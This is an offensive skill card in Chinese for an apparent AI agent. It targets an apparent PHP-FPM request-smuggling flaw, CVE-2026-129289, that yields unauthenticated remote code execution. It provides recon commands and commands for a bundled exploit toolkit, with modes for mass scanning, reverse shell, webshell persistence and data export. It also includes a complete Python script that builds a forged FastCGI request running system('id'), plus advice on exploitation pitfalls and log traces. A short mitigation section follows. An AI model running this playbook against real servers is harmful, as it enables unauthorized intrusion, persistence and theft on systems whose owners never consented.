---
name: php-fpm-unread-body-smuggling
aliases: ["body里塞fastcgi请求", "nginx后面fastcgi复用连接", "fastcgi请求藏body里打"]
description: >-
 Use when 目标 PHP-FPM/LSAPI 前置了 nginx/Apache/HAProxy 且可能开后端长连接：
 CVE-2026-129289（CVSS 9.2，CWE-444/670）未读 HTTP body 未丢弃 + FastCGI 连接复用 → 攻击者
 在 body 里藏一整条 FastCGI 请求 → PHP_ADMIN_VALUE 注入 → 未认证 RCE。含判定命令、
 现成工具链（multipart 走私/direct FPM/扫码/webshell/反连）、手工 FCGI blob。
 触发：php-fpm 走私、fastcgi_keep_conn、enablereuse、PHP 8.4.27、PHP_ADMIN_VALUE RCE。
metadata:
  hermes:
    tags: php-fpm fastcgi 请求走私 request-smuggling cwe-444 cve-2026 php_admin_value auto_prepend_file allow_url_include rce lsapi nginx keep_conn enablereuse haproxy 9000 未认证 1day
---

# PHP-FPM 未读 body 走私 → 未认证 RCE（CVE-2026-129289）

PHP 官方 GHSA：`GHSA-qc49-hpvq-g2w6`（2026-11-19 公开，PHP Group 作为 CNA）。CVSS 3.1 **9.2**，
CWE-444 + CWE-670。**漏洞代码从 PHP 5.6.0 就在**，修复于 8.2.36 / 8.3.37 / 8.4.28 / 8.5.13。

## 根因（一段话）

`php://input` 是**惰性流**：应用打开它不等于读完。请求关闭时 PHP 把「流存在」当成「body 已处理」，
跳过了丢弃残留输入的清理 → body 尾部字节留在连接里。若前端开了 FastCGI **连接复用**
（`FCGI_KEEP_CONN`），PHP-FPM 会把残留字节当成**下一条 FastCGI 请求**来解析，
于是攻击者塞进去的 `FCGI_BEGIN_REQUEST + PARAMS` 就成了一个「前端从未创建、也从未授权」的请求。
伪造的参数里放 `PHP_ADMIN_VALUE: allow_url_include=1\nauto_prepend_file=php://input`，
让这条伪造请求自己的 STDIN 当 PHP 代码执行 → **未认证 RCE，worker 权限**。
而且改过的 admin 值会**留在同一个 worker 上影响后续请求**。

配套还需要一个「畸形 multipart，让 PHP 的 multipart 解析器停在可预测位置」，
常见触发面：框架在**路由/鉴权之前**就创建了 input stream（哪怕该端点根本不用 body）。

## 影响面 / 前置三件套

| PHP 分支 | 受影响 | 修复 |
|---|---|---|
| 8.2 | < 8.2.36 | 8.2.36 |
| 8.3 | < 8.3.37 | 8.3.37 |
| 8.4 | < 8.4.28 | 8.4.28 |
| 8.5 | < 8.5.13 | 8.5.13 |

可打必须**同时**满足：

1. 前端到后端**持久连接**：nginx `fastcgi_keep_conn on`（或 upstream `keepalive N`）、
   Apache `mod_proxy_fcgi` + `enablereuse=on`、HAProxy 保留后端连接、LSAPI。
   **默认一次性连接的 nginx/Apache 配置打不动**（官方原话）。
2. 应用某条路径打开 `php://input` 但**没读完**（框架级行为，命中率比想象高）。
3. 知道一个**磁盘上真实存在**的 `.php` 脚本路径（`SCRIPT_FILENAME` 用；`security.limit_extensions` 只要 `.php`）。

LSAPI 分支：同一清理缺陷会让请求流错位、打断后续请求，但 `PHP_ADMIN_VALUE` 那条 RCE 链只对 FPM 成立。

## 判定（先看这三条，别盲打）

```bash
# 1) 前端是否复用后端连接（有配置读权限时最快）
grep -rn 'fastcgi_keep_conn' /etc/nginx/ 2>/dev/null
grep -rnE 'keepalive\s+[1-9]' /etc/nginx/ 2>/dev/null
grep -rn 'enablereuse' /etc/apache2/ /etc/httpd/ 2>/dev/null

# 2) PHP 版本（响应头 / phpinfo / 报错页 / 静态文件）
curl -sI https://target/ | grep -iE 'x-powered-by|server'
curl -s https://target/phpinfo.php | grep -oE 'PHP Version [0-9.]+'

# 3) FPM 是否直接暴露（暴露即另一条更好走的路：direct 模式）
nmap -Pn -p 9000 --open target
curl -s -m 5 http://target:9000/ -o /dev/null -w '%{http_code}\n'   # 常见 403/空白也算活着
```

框架侧「打开 php://input 不读完」的探测：向一个不吃 body 的端点（GET 路由、鉴权前的 404）
POST 一个畸形 multipart，观察是否出现 `PHP Fatal error` / 解析告警——有回显就是强信号。

## 利用 A：现成工具链（本卡 `scripts/poc-toolkit/`，MIT，作者 tc4dy）

```bash
cd scripts/poc-toolkit && pip3 install -r requirements.txt   # 只依赖 requests[socks]

# 版本/面判定（读 Server/X-Powered-By，比对受影响区间）
python3 exploit/exploit.py --mode check --target https://target/

# 主路：multipart 走私（前置满足时才是真 RCE 路）
python3 exploit/exploit.py --mode smuggle --target https://target/ \
  --script /var/www/html/index.php --cmd 'id'

# 备用路：FPM 直连（:9000/socket 暴露时最稳，不依赖走私前置）
python3 exploit/exploit.py --mode direct --fpm-host 10.0.0.5 --fpm-port 9000 \
  --script /var/www/html/index.php --cmd 'id'

# 其余：--mode scan(批扫) / shell(反连) / persist(落 webshell) / export(取数据)
python3 exploit/exploit.py --mode scan -l targets.txt --proxy socks5://127.0.0.1:1080
```

命中判据：响应里出现命令输出首 token 或 `uid=`/`gid=`（工具自己就按这个判 `RCE_CONFIRMED`）。

## 利用 B：手搓 FCGI blob（不依赖工具，最可控）

```python
import socket, struct
def hdr(t, rid, n, pad=0): return struct.pack('!BBHHBB', 1, t, rid, n, pad, 0)
def ln(n): return bytes([n]) if n < 128 else struct.pack('!I', n | 0x80000000)
def params(kv, rid=1):
    raw = b''.join(ln(len(k.encode())) + ln(len(v.encode())) + k.encode() + v.encode() for k, v in kv.items())
    return b''.join(hdr(4, rid, len(raw[i:i+65534])) + raw[i:i+65534] for i in range(0, len(raw), 65534)) + hdr(4, rid, 0)
code = b'<?php system("id"); ?>'
kv = {
 'SCRIPT_FILENAME': '/var/www/html/index.php',      # 必须真实存在且 .php
 'REQUEST_METHOD': 'POST', 'SERVER_PROTOCOL': 'HTTP/1.1', 'GATEWAY_INTERFACE': 'FastCGI/1.0',
 'REDIRECT_STATUS': '100', 'SERVER_SOFTWARE': 'smuggle', 'REMOTE_ADDR': '127.0.0.1',
 'SERVER_NAME': 'localhost', 'SERVER_PORT': '80', 'DOCUMENT_ROOT': '/var/www/html',
 'CONTENT_TYPE': 'application/x-www-form-urlencoded', 'CONTENT_LENGTH': str(len(code)),
 'PHP_ADMIN_VALUE': 'allow_url_include=1\nauto_prepend_file=php://input',
}
blob = hdr(1, 1, 8) + struct.pack('!HB5x', 1, 0) + params(kv) + hdr(5, 1, len(code)) + code + hdr(5, 1, 0)
s = socket.create_connection(('127.0.0.1', 9000), 10); s.sendall(blob)
print(s.recv(65535)[8:].decode('utf-8', 'replace'))
```

走私模式只需把这段 blob 塞进合法 multipart 的某个 `filename=` 分段之后（工具里是
`name="b"; filename="b"` 那段），并保证 body 长度/边界让 PHP 解析器停在 blob 起点前。

## 修复 / 缓解

- 升级到 8.2.36 / 8.3.37 / 8.4.28 / 8.5.13（官方修法：按「body 是否真的读完」来 drain，
  且上一条 STDIN 记录不完整时直接关连接而不是继续解析）。
- 暂时降级：nginx 关 `fastcgi_keep_conn`、Apache 关 `enablereuse`、或让前端每请求关连接。
- 应用侧：请求结束前把 `php://input` 读到 EOF（官方说错误路径/关机场景下不可靠，不能当唯一缓解）。
- 永远不要把 FPM/LSAPI 监听直接暴露给不可信网络。

## 坑

- `fastcgi_keep_conn off`（或 upstream 无 `keepalive`）= **不适用**，别把未命中写成「目标有洞」。
- 走私成功但 `SCRIPT_FILENAME` 指向不存在的文件 → 回 `Primary script unknown`/`Access denied`，
  看起来像失败，实际是参数错：换成真实存在的 `index.php`。
- `allow_url_include` 必须走 `PHP_ADMIN_VALUE`（`PHP_INI_SYSTEM` 级），`PHP_VALUE` 无效。
- 官方明确：这条链只对 FPM 成立；LSAPI 只能制造 desync（打乱后续请求），别宣称 LSAPI RCE。
- 走私请求的 `REMOTE_ADDR` 是我们自己填的 → 审计日志里会看到「内网 IP 访问」，是个暴露特征。
- admin 值会**残留在 worker**：后续正常请求也可能带上 `auto_prepend_file`，验证时先打一条无害命令再收手，
  否则会把整条 worker 池搞成半砖。

## 关联

- `php-fpm-fastcgi-rce`：FPM socket / `:9000` 直连的协议硬事实 + open_basedir / disable_functions 三级阶梯（本卡 direct 模式复用它的参数约束）。
- `hunt-http-smuggling`：通用走私判据。
- `1day-nuclei-kit`：批量面扫描。

---

## 脚本清单

本卡自带 14 个脚本（`scripts/` 下含分组子目录）。

| 文件 | 用途 |
|---|---|
| `poc-toolkit/.gitignore` | (无说明) |
| `poc-toolkit/LICENSE` | (无说明) |
| `poc-toolkit/README.md` | (无说明) |
| `poc-toolkit/SOURCE.md` | (无说明) |
| `poc-toolkit/exploit/exploit.py` | (无说明) |
| `poc-toolkit/lib/config.py` | (无说明) |
| `poc-toolkit/lib/fcgi.py` | (无说明) |
| `poc-toolkit/lib/http_client.py` | (无说明) |
| `poc-toolkit/lib/logger.py` | (无说明) |
| `poc-toolkit/lib/php_ranges.py` | (无说明) |
| `poc-toolkit/lib/reporting.py` | (无说明) |
| `poc-toolkit/poc/poc.py` | (无说明) |
| `poc-toolkit/requirements.txt` | (无说明) |
| `poc-toolkit/scanner/scanner.py` | (无说明) |
